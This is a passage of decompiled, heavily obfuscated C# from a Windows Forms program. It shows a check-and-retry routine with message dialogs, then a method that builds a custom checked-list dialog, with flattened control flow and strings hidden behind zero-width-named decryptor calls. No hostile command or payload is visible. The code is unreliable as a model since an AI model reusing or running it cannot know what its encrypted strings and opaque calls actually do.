					if (kM != 99)
					{
						_dK(null, 2, _003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-624585717), _003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(2128073694), "", _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1631906909), "");
						return false;
					}
					goto IL_019c;
					IL_0115:
					kM = _dj._kM;
					if (kM != 1)
					{
						num3 = ((int)num2 * -2105720788) ^ 0x39F7F816;
						continue;
					}
					goto IL_019c;
					IL_0180:
					if (kM != 3)
					{
						num3 = ((int)num2 * -988885784) ^ -465985990;
						continue;
					}
					goto IL_019c;
					IL_019c:
					try
					{
						_dj._TI();
					}
					catch
					{
					}
					goto end_IL_008a;
					IL_0169:
					if (kM != 8)
					{
						num3 = (int)(num2 * 1105357960) ^ -1087540297;
						continue;
					}
					goto IL_019c;
					IL_00fb:
					if (kM != 2)
					{
						num3 = ((int)num2 * -1294905380) ^ -1494740337;
						continue;
					}
					goto IL_019c;
					IL_0152:
					if (kM != 7)
					{
						num3 = (int)(num2 * 1271946439) ^ -639437599;
						continue;
					}
					goto IL_019c;
					IL_00cd:
					if (kM != 4)
					{
						num3 = ((int)num2 * -767762872) ^ 0x1D55FB6D;
						continue;
					}
					goto IL_019c;
					IL_0132:
					if (_dj._OF(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(470151687)))
					{
						goto end_IL_008a;
					}
					num3 = 379661438;
					continue;
					IL_00e4:
					if (kM != 6)
					{
						num3 = ((int)num2 * -350660771) ^ 0x61188ADE;
						continue;
					}
					goto IL_019c;
				}
				continue;
				end_IL_008a:
				break;
			}
		}
		object[] array = default;
		bool flag = default;
		string text2 = default;
		string text3 = default;
		string text4 = default;
		bool result = default;
		string text6 = default;
		string text7 = default;
		while (true)
		{
			if (_dj._Lk)
			{
				int num4 = 976625186;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num4 ^ 0x737AE612)) % 12)
					{
					case 9u:
						num4 = 1081982127;
						continue;
					case 7u:
						array[2] = _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1684101229);
						num4 = 539782982;
						continue;
					case 10u:
						array[4] = _003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-1433859892);
						num4 = 109610838;
						continue;
					case 11u:
						array[6] = _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1327233731);
						num4 = 456070181;
						continue;
					case 6u:
						array[1] = ((_dj._af() != null) ? _dj._af().Length : 0);
						num4 = 433155741;
						continue;
					case 4u:
						array = new object[8]
						{
							_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-955976625),
							null,
							null,
							null,
							null,
							null,
							null,
							null
						};
						num4 = 536688156;
						continue;
					case 0u:
						array[3] = _dj._Lf() != null;
						num4 = ((int)num2 * -1724992643) ^ 0x24F75914;
						continue;
					case 1u:
						break;
					case 8u:
						array[5] = _dj._cK();
						num4 = ((int)num2 * -2133403274) ^ 0x689EA289;
						continue;
					case 3u:
						array[7] = _dj._TE();
						num4 = ((int)num2 * -546803424) ^ 0x5F088510;
						continue;
					case 2u:
						_dj._pi(string.Concat(array));
						flag = _dj._Lf() != null;
						num4 = (int)((num2 * 1694196123) ^ 0x5806177D);
						continue;
					default:
						goto IL_0364;
					}
					break;
				}
				continue;
			}
			goto IL_0834;
			IL_0834:
			if (_dj._fl())
			{
				try
				{
					_dj._SI(true, out var _);
				}
				catch
				{
				}
				if (_dj._Lk)
				{
					goto IL_0856;
				}
			}
			goto IL_09de;
			IL_085b:
			int num5;
			while (true)
			{
				uint num2;
				switch ((num2 = (uint)(num5 ^ 0x737AE612)) % 14)
				{
				case 11u:
					break;
				case 6u:
					goto IL_08a9;
				case 9u:
					goto IL_08c5;
				case 1u:
					goto IL_08ec;
				case 3u:
					_2b();
					num5 = ((int)num2 * -436667773) ^ 0x5E15E491;
					continue;
				case 8u:
				{
					int num8;
					int num9;
					if (_dj._Lf() != null)
					{
						num8 = 2143939365;
						num9 = num8;
					}
					else
					{
						num8 = 1594085914;
						num9 = num8;
					}
					num5 = num8 ^ (int)(num2 * 866074191);
					continue;
				}
				case 13u:
					goto IL_094f;
				case 7u:
				{
					int num6;
					int num7;
					if (_dj._Lf() == null)
					{
						num6 = 1489422174;
						num7 = num6;
					}
					else
					{
						num6 = 1752216337;
						num7 = num6;
					}
					num5 = num6 ^ ((int)num2 * -1427693082);
					continue;
				}
				case 2u:
					text2 = _003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(-1613840383);
					num5 = 1791128453;
					continue;
				case 5u:
					return false;
				case 0u:
					return true;
				case 10u:
					goto IL_09de;
				case 12u:
					_2b();
					return true;
				default:
					goto end_IL_02e8;
				}
				break;
				IL_094f:
				text3 = _El(null, _dj._7E(), text2, text4);
				int num10;
				if (text3 == null)
				{
					num5 = 82816205;
					num10 = num5;
				}
				else
				{
					num5 = 1522309066;
					num10 = num5;
				}
				continue;
				IL_08c5:
				int num11;
				if (!_dj._OF(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1514779156)))
				{
					num5 = 1406630850;
					num11 = num5;
				}
				else
				{
					num5 = 1177091598;
					num11 = num5;
				}
				continue;
				IL_08a9:
				text4 = text3;
				int num12;
				if (_dj._Lk)
				{
					num5 = 871393559;
					num12 = num5;
				}
				else
				{
					num5 = 1621746720;
					num12 = num5;
				}
				continue;
				IL_08ec:
				int num13;
				if (!_dj._OF(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(470151687)))
				{
					num5 = 1621746720;
					num13 = num5;
				}
				else
				{
					num5 = 266865591;
					num13 = num5;
				}
			}
			goto IL_0856;
			IL_0364:
			string text5 = null;
			try
			{
				bool flag2 = _dj._SI(false, out text5);
				while (true)
				{
					IL_036f:
					int num14 = 290775980;
					while (true)
					{
						uint num2;
						switch ((num2 = (uint)(num14 ^ 0x737AE612)) % 14)
						{
						case 11u:
							break;
						default:
							goto end_IL_0374;
						case 3u:
						{
							int num25;
							int num26;
							if (_dj._xh != 1)
							{
								num25 = 927147388;
								num26 = num25;
							}
							else
							{
								num25 = 184655384;
								num26 = num25;
							}
							num14 = num25 ^ (int)(num2 * 705733290);
							continue;
						}
						case 9u:
						{
							int num23;
							int num24;
							if (_dj._xh != 6)
							{
								num23 = -844903133;
								num24 = num23;
							}
							else
							{
								num23 = -921270376;
								num24 = num23;
							}
							num14 = num23 ^ (int)(num2 * 880267138);
							continue;
						}
						case 1u:
						{
							int num31;
							int num32;
							if (_dj._xh == 3)
							{
								num31 = 1883298914;
								num32 = num31;
							}
							else
							{
								num31 = 1183979855;
								num32 = num31;
							}
							num14 = num31 ^ ((int)num2 * -1237540544);
							continue;
						}
						case 2u:
							_dK(null, 2, _003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(1329371652), _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-293610708), text5, _003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(1446309704), "");
							result = false;
							num14 = 295190385;
							continue;
						case 8u:
						{
							int num27;
							int num28;
							if (flag2)
							{
								num27 = -446975605;
								num28 = num27;
							}
							else
							{
								num27 = -1734277774;
								num28 = num27;
							}
							num14 = num27 ^ (int)(num2 * 1618459067);
							continue;
						}
						case 10u:
						{
							int num17;
							int num18;
							if (_dj._xh != 2)
							{
								num17 = 806484595;
								num18 = num17;
							}
							else
							{
								num17 = 699689406;
								num18 = num17;
							}
							num14 = num17 ^ (int)(num2 * 278385355);
							continue;
						}
						case 7u:
						{
							int num19;
							int num20;
							if (_dj._xh != 7)
							{
								num19 = -1669276311;
								num20 = num19;
							}
							else
							{
								num19 = -1769762549;
								num20 = num19;
							}
							num14 = num19 ^ (int)(num2 * 1056107419);
							continue;
						}
						case 6u:
						{
							int num29;
							int num30;
							if (!flag)
							{
								num29 = -52859368;
								num30 = num29;
							}
							else
							{
								num29 = -1804398975;
								num30 = num29;
							}
							num14 = num29 ^ ((int)num2 * -121440043);
							continue;
						}
						case 12u:
						{
							int num21;
							int num22;
							if (_dj._xh != 8)
							{
								num21 = -1799806870;
								num22 = num21;
							}
							else
							{
								num21 = -1298367056;
								num22 = num21;
							}
							num14 = num21 ^ (int)(num2 * 1753968801);
							continue;
						}
						case 4u:
							_dj._pi(_003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-1386097898) + _dj._xh);
							num14 = 5099073;
							continue;
						case 0u:
						{
							int num15;
							int num16;
							if (!string.IsNullOrEmpty(text5))
							{
								num15 = 225616858;
								num16 = num15;
							}
							else
							{
								num15 = 1725831643;
								num16 = num15;
							}
							num14 = num15 ^ (int)(num2 * 337325977);
							continue;
						}
						case 13u:
							goto end_IL_0374;
						case 5u:
							goto end_IL_02e8;
						}
						goto IL_036f;
						continue;
						end_IL_0374:
						break;
					}
					break;
				}
			}
			catch
			{
			}
			int num33 = 0;
			while (true)
			{
				IL_0786:
				if (_dj._Lf() == null)
				{
					try
					{
						bool flag3 = _dj._SI(true, out text6);
						object[] array2 = new object[6];
						while (true)
						{
							IL_05a3:
							int num34 = 231678904;
							while (true)
							{
								uint num2;
								switch ((num2 = (uint)(num34 ^ 0x737AE612)) % 7)
								{
								case 3u:
									break;
								default:
									goto end_IL_05a8;
								case 1u:
									array2[5] = _dj._Lf() != null;
									_dj._pi(string.Concat(array2));
									num34 = (int)(num2 * 759509918) ^ -1070963016;
									continue;
								case 5u:
									array2[4] = _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(743717447);
									num34 = 2056758911;
									continue;
								case 4u:
									array2[0] = _003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-136588402);
									array2[1] = flag3;
									num34 = 1532298562;
									continue;
								case 2u:
									array2[2] = _003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(318651749);
									num34 = 805107283;
									continue;
								case 6u:
									array2[3] = ((text6 == null) ? _003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(398839819) : text6);
									num34 = 1175588820;
									continue;
								case 0u:
									goto end_IL_05a8;
								}
								goto IL_05a3;
								continue;
								end_IL_05a8:
								break;
							}
							break;
						}
					}
					catch (Exception ex)
					{
						while (true)
						{
							IL_0685:
							int num35 = 1843432237;
							while (true)
							{
								uint num2;
								switch ((num2 = (uint)(num35 ^ 0x737AE612)) % 3)
								{
								case 0u:
									break;
								case 2u:
									goto IL_06a8;
								default:
									_dj._pi(_003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(58610524) + ex);
									goto end_IL_068a;
								}
								goto IL_0685;
								IL_06a8:
								text6 = null;
								num35 = ((int)num2 * -433100306) ^ 0x26451836;
								continue;
								end_IL_068a:
								break;
							}
							break;
						}
					}
					if (_dj._Lf() == null)
					{
						while (true)
						{
							int num36 = 1331546782;
							while (true)
							{
								uint num2;
								switch ((num2 = (uint)(num36 ^ 0x737AE612)) % 3)
								{
								case 0u:
									break;
								case 1u:
									goto IL_0702;
								default:
									goto end_IL_06df;
								}
								break;
								IL_0702:
								if (num33 < 2)
								{
									num36 = (int)((num2 * 134150485) ^ 0x219D8E12);
									continue;
								}
								goto IL_072c;
							}
							continue;
							end_IL_06df:
							break;
						}
						num33++;
						try
						{
							Thread.Sleep(1200);
						}
						catch
						{
						}
						continue;
					}
					goto IL_0823;
				}
				int num37 = 1951537124;
				goto IL_0738;
				IL_07b8:
				string text8;
				text7 = text8;
				num37 = 1724698535;
				goto IL_0738;
				IL_0738:
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num37 ^ 0x737AE612)) % 8)
					{
					case 7u:
						break;
					case 1u:
						goto IL_076d;
					case 2u:
						goto IL_0786;
					case 3u:
						goto IL_0797;
					case 0u:
						return false;
					case 5u:
						goto IL_07d9;
					case 6u:
						goto IL_0823;
					default:
						goto end_IL_0786;
					}
					break;
					IL_07d9:
					int num38;
					if (_dK(null, 2, _003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(1919635396), _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-626024576), text7, _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1016722187), "") != DialogResult.OK)
					{
						num37 = 204241882;
						num38 = num37;
					}
					else
					{
						num37 = 260246352;
						num38 = num37;
					}
					continue;
					IL_076d:
					if (text6.Length != 0)
					{
						num37 = (int)(num2 * 165579104) ^ -1628350479;
						continue;
					}
					goto IL_07ac;
				}
				goto IL_0733;
				IL_0797:
				text8 = _003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(575839561) + text6;
				goto IL_07b8;
				IL_0733:
				num37 = 2055327499;
				goto IL_0738;
				IL_0823:
				_2b();
				return true;
				IL_072c:
				num33 = 0;
				if (text6 != null)
				{
					goto IL_0733;
				}
				goto IL_07ac;
				IL_07ac:
				text8 = _003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(392339655);
				goto IL_07b8;
				continue;
				end_IL_0786:
				break;
			}
			goto IL_0834;
			IL_0856:
			num5 = 1252965562;
			goto IL_085b;
			IL_09de:
			text2 = null;
			text4 = null;
			num5 = 1791128453;
			goto IL_085b;
			continue;
			end_IL_02e8:
			break;
		}
		return result;
	}

	[MethodImpl(MethodImplOptions.NoInlining)]
	public static List<int> _EJ(IWin32Window P_0, string P_1, string P_2, string[] P_3, bool[] P_4, long[] P_5, string P_6, string P_7)
	{
		Panel panel3 = default;
		int num8 = default;
		Form _ni = default;
		Panel panel = default;
		int num11 = default;
		int num3 = default;
		int height = default;
		Button button3 = default;
		CheckedListBox _1G = default;
		bool[] _Xh = default;
		Action<int, CheckState> _sm = default;
		Button button4 = default;
		Button button = default;
		int num10 = default;
		int num6 = default;
		Font font2 = default;
		Panel panel2 = default;
		int num4 = default;
		Label label = default;
		int num7 = default;
		Size size = default;
		Font font = default;
		Button button2 = default;
		int num9 = default;
		Label label3 = default;
		Size size2 = default;
		int num12 = default;
		Label label2 = default;
		Label value = default;
		long[] _HE = default;
		List<int> _dC = default;
		bool _ph = default;
		Point _Ok = default;
		while (true)
		{
			int num = -758698991;
			while (true)
			{
				uint num2;
				switch ((num2 = (uint)(num ^ -2061143863)) % 76)
				{
				case 64u:
					break;
				case 17u:
					panel3.Size = new Size(num8, 4);
					panel3.BackColor = _Di;
					_ni.Controls.Add(panel3);
					num = ((int)num2 * -221520675) ^ 0x43CBDCE2;
					continue;
				case 16u:
					panel3.Location = new Point(0, 0);
					num = ((int)num2 * -474150419) ^ -600914572;
					continue;
				case 45u:
					panel.Size = new Size(3, num11);
					panel.BackColor = _Di;
					num = ((int)num2 * -421269829) ^ -1890225967;
					continue;
				case 74u:
					num3 += height + 12;
					num = ((int)num2 * -66045969) ^ 0x1E5D8519;
					continue;
				case 49u:
					button3.Font = _3E;
					num = (int)(num2 * 1852988888) ^ -960076291;
					continue;
				case 7u:
					_1G.ItemCheck += (object obj2, ItemCheckEventArgs e) =>
					{
						if (_Xh != null)
						{
							goto IL_0008;
						}
						goto IL_006a;
						IL_0008:
						int num24 = 490593758;
						goto IL_000d;
						IL_000d:
						while (true)
						{
							uint num25;
							switch ((num25 = (uint)(num24 ^ 0x7CF99FC7)) % 8)
							{
							case 0u:
								break;
							default:
								return;
							case 1u:
							{
								int num28;
								int num29;
								if (e.Index < _Xh.Length)
								{
									num28 = -86210198;
									num29 = num28;
								}
								else
								{
									num28 = -691171311;
									num29 = num28;
								}
								num24 = num28 ^ ((int)num25 * -329970021);
								continue;
							}
							case 5u:
								goto IL_006a;
							case 7u:
								e.NewValue = CheckState.Unchecked;
								num24 = ((int)num25 * -1089323610) ^ 0x283D25F6;
								continue;
							case 6u:
							{
								int num30;
								int num31;
								if (!_Xh[e.Index])
								{
									num30 = 1505658912;
									num31 = num30;
								}
								else
								{
									num30 = 72075585;
									num31 = num30;
								}
								num24 = num30 ^ (int)(num25 * 1360524591);
								continue;
							}
							case 3u:
								return;
							case 4u:
							{
								int num26;
								int num27;
								if (e.NewValue != CheckState.Checked)
								{
									num26 = 1385133514;
									num27 = num26;
								}
								else
								{
									num26 = 1511351496;
									num27 = num26;
								}
								num24 = num26 ^ (int)(num25 * 1080492518);
								continue;
							}
							case 2u:
								return;
							}
							break;
						}
						goto IL_0008;
						IL_006a:
						_sm(e.Index, e.NewValue);
						num24 = 1148280445;
						goto IL_000d;
					};
					num = ((int)num2 * -1417238543) ^ -583861280;
					continue;
				case 59u:
					_ni.Controls.Add(_1G);
					num = (int)((num2 * 1787657144) ^ 0x1AEACB9B);
					continue;
				case 53u:
					button4.Click += delegate
					{
						int num24 = 0;
						while (true)
						{
							int num25 = 1378578319;
							while (true)
							{
								uint num26;
								switch ((num26 = (uint)(num25 ^ 0x23D77C5C)) % 10)
								{
								case 3u:
									break;
								default:
									return;
								case 5u:
									num25 = (int)(num26 * 1517814601) ^ -209873754;
									continue;
								case 8u:
								{
									int num30;
									int num31;
									if (!_Xh[num24])
									{
										num30 = -1055179851;
										num31 = num30;
									}
									else
									{
										num30 = -463367788;
										num31 = num30;
									}
									num25 = num30 ^ ((int)num26 * -2091307176);
									continue;
								}
								case 1u:
								{
									int num29;
									if (num24 < _1G.Items.Count)
									{
										num25 = 1230102612;
										num29 = num25;
									}
									else
									{
										num25 = 1374334442;
										num29 = num25;
									}
									continue;
								}
								case 4u:
								{
									int num32;
									if (_Xh != null)
									{
										num25 = 1055634732;
										num32 = num25;
									}
									else
									{
										num25 = 1605248165;
										num32 = num25;
									}
									continue;
								}
								case 2u:
								{
									int num27;
									int num28;
									if (num24 >= _Xh.Length)
									{
										num27 = -2090123819;
										num28 = num27;
									}
									else
									{
										num27 = -1601229814;
										num28 = num27;
									}
									num25 = num27 ^ (int)(num26 * 1654342401);
									continue;
								}
								case 7u:
									_1G.SetItemChecked(num24, value: true);
									num25 = 2060750468;
									continue;
								case 0u:
									num24++;
									num25 = 494449805;
									continue;
								case 6u:
									_sm(-1, CheckState.Unchecked);
									num25 = (int)((num26 * 1066884216) ^ 0x249E093);
									continue;
								case 9u:
									return;
								}
								break;
							}
						}
					};
					_ni.Controls.Add(button4);
					num = ((int)num2 * -876482928) ^ 0x608262FC;
					continue;
				case 41u:
				{
					int num18;
					int num19;
					if (P_7.Length > 0)
					{
						num18 = -1484960888;
						num19 = num18;
					}
					else
					{
						num18 = -791513310;
						num19 = num18;
					}
					num = num18 ^ ((int)num2 * -1138812187);
					continue;
				}
				case 34u:
					num8 = 580;
					num = (int)((num2 * 1150436392) ^ 0x5A33D934);
					continue;
				case 72u:
					panel.Location = new Point(0, 0);
					num = (int)(num2 * 1620782) ^ -1335358412;
					continue;
				case 10u:
					_ni.Controls.Add(button);
					num = (int)((num2 * 815154602) ^ 0x39B8AFD1);
					continue;
				case 13u:
					num10 = num8 - num6 * 2;
					font2 = new Font(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1508940790), 12.5f, FontStyle.Bold);
					num = -363991833;
					continue;
				case 12u:
					_ni.KeyPreview = true;
					num = (int)(num2 * 148406081) ^ -2005159266;
					continue;
				case 9u:
					num6 = 26;
					num = (int)((num2 * 220654055) ^ 0x4490044B);
					continue;
				case 54u:
					panel2.Location = new Point(num6, num3);
					num = ((int)num2 * -2102533785) ^ -1752541922;
					continue;
				case 68u:
					panel = new Panel();
					num = ((int)num2 * -389124717) ^ -1801002507;
					continue;
				case 60u:
					_ni.ShowInTaskbar = false;
					_ni.BackColor = _qD;
					num = ((int)num2 * -2126670896) ^ -676269075;
					continue;
				case 63u:
					panel3 = new Panel();
					num = ((int)num2 * -2074523716) ^ 0x5289A221;
					continue;
				case 58u:
					_sm(-1, CheckState.Unchecked);
					num = ((int)num2 * -2063740569) ^ 0x2A3E2F00;
					continue;
				case 56u:
					num4 = 36;
					num = (int)((num2 * 549171870) ^ 0x7B5F6150);
					continue;
				case 70u:
					label = new Label();
					num = ((int)num2 * -1850713438) ^ 0x6665AFFE;
					continue;
				case 11u:
					label.Text = P_1;
					num = (int)((num2 * 1203527037) ^ 0x51F3EC10);
					continue;
				case 48u:
				{
					int num23;
					if (num7 >= P_3.Length)
					{
						num = -39851598;
						num23 = num;
					}
					else
					{
						num = -1862822086;
						num23 = num;
					}
					continue;
				}
				case 21u:
					size = TextRenderer.MeasureText(P_2, font, new Size(num10, 0), TextFormatFlags.WordBreak);
					num = ((int)num2 * -6560516) ^ -2094433658;
					continue;
				case 62u:
				{
					int num21;
					int num22;
					if (P_2.Length > 0)
					{
						num21 = -886179424;
						num22 = num21;
					}
					else
					{
						num21 = -858412573;
						num22 = num21;
					}
					num = num21 ^ ((int)num2 * -1267633726);
					continue;
				}
				case 32u:
					button2 = _1f(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-185683951), num8 - num6 - num9 - 10 - 104, num3, 104, num4, 2);
					button2.DialogResult = DialogResult.Cancel;
					_ni.Controls.Add(button2);
					num = -817927723;
					continue;
				case 67u:
					panel2.Controls.Add(label3);
					num = (int)((num2 * 551704418) ^ 0x46D43D2);
					continue;
				case 36u:
					size2 = TextRenderer.MeasureText(P_7, _3E, new Size(num10 - 34, 0), TextFormatFlags.WordBreak);
					num11 = size2.Height + 22;
					panel2 = new Panel();
					num = ((int)num2 * -1798930463) ^ -1631094549;
					continue;
				case 50u:
					panel2.Region = new Region(_Nd(new Rectangle(0, 0, num10, num11), 8));
					num = ((int)num2 * -1640458939) ^ 0x79193B63;
					continue;
				case 19u:
					label3.Location = new Point(15, 10);
					label3.Size = new Size(num10 - 30, size2.Height + 2);
					num = ((int)num2 * -10305023) ^ 0x637FD3B1;
					continue;
				case 26u:
					num9 = 132;
					num = -1791891503;
					continue;
				case 46u:
					num3 += 4;
					num = -26843461;
					continue;
				case 25u:
					_1G.ForeColor = _7d;
					_1G.BorderStyle = BorderStyle.FixedSingle;
					_1G.CheckOnClick = true;
					num = ((int)num2 * -1207046188) ^ -1638896963;
					continue;
				case 38u:
				{
					num12 = P_3.Length * 25 + 8;
					int num20;
					if (num12 <= 250)
					{
						num = -948946864;
						num20 = num;
					}
					else
					{
						num = -225502459;
						num20 = num;
					}
					continue;
				}
				case 40u:
					num12 = 56;
					num = (int)((num2 * 339601188) ^ 0x60138072);
					continue;
				case 39u:
					button4 = _1f(_003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-798728348), num6, num3 + 1, 66, 26, 2);
					button4.Font = _3E;
					num = -188968356;
					continue;
				case 18u:
					num3 += num12 + 8;
					num = (int)((num2 * 1240095471) ^ 0x169E9C10);
					continue;
				case 37u:
					button3 = _1f(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(1209052941), num6 + 74, num3 + 1, 78, 26, 2);
					num = -395621928;
					continue;
				case 42u:
					_ni.Text = P_1;
					_ni.Width = num8;
					num = (int)(num2 * 1822051285) ^ -1028284125;
					continue;
				case 31u:
					label3.BackColor = Color.Transparent;
					num = (int)(num2 * 1558704816) ^ -1872574338;
					continue;
				case 71u:
					height = size.Height;
					label2 = new Label();
					num = (int)((num2 * 1696520926) ^ 0x7C096C66);
					continue;
				case 30u:
					font = new Font(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-226888411), 10f);
					_ni = new Form();
					_ni.FormBorderStyle = FormBorderStyle.None;
					_ni.StartPosition = FormStartPosition.CenterParent;
					num = -1796565735;
					continue;
				case 4u:
					_1G.IntegralHeight = false;
					num7 = 0;
					num = ((int)num2 * -194593461) ^ -2087248059;
					continue;
				case 23u:
					_1G.Items.Add(P_3[num7], isChecked: false);
					num = -515100649;
					continue;
				case 22u:
					label.Font = font2;
					label.ForeColor = _7d;
					label.BackColor = Color.Transparent;
					label.Location = new Point(num6, 18);
					num = ((int)num2 * -1368830090) ^ 0x7FAE3CA0;
					continue;
				case 2u:
					_1G.Font = font;
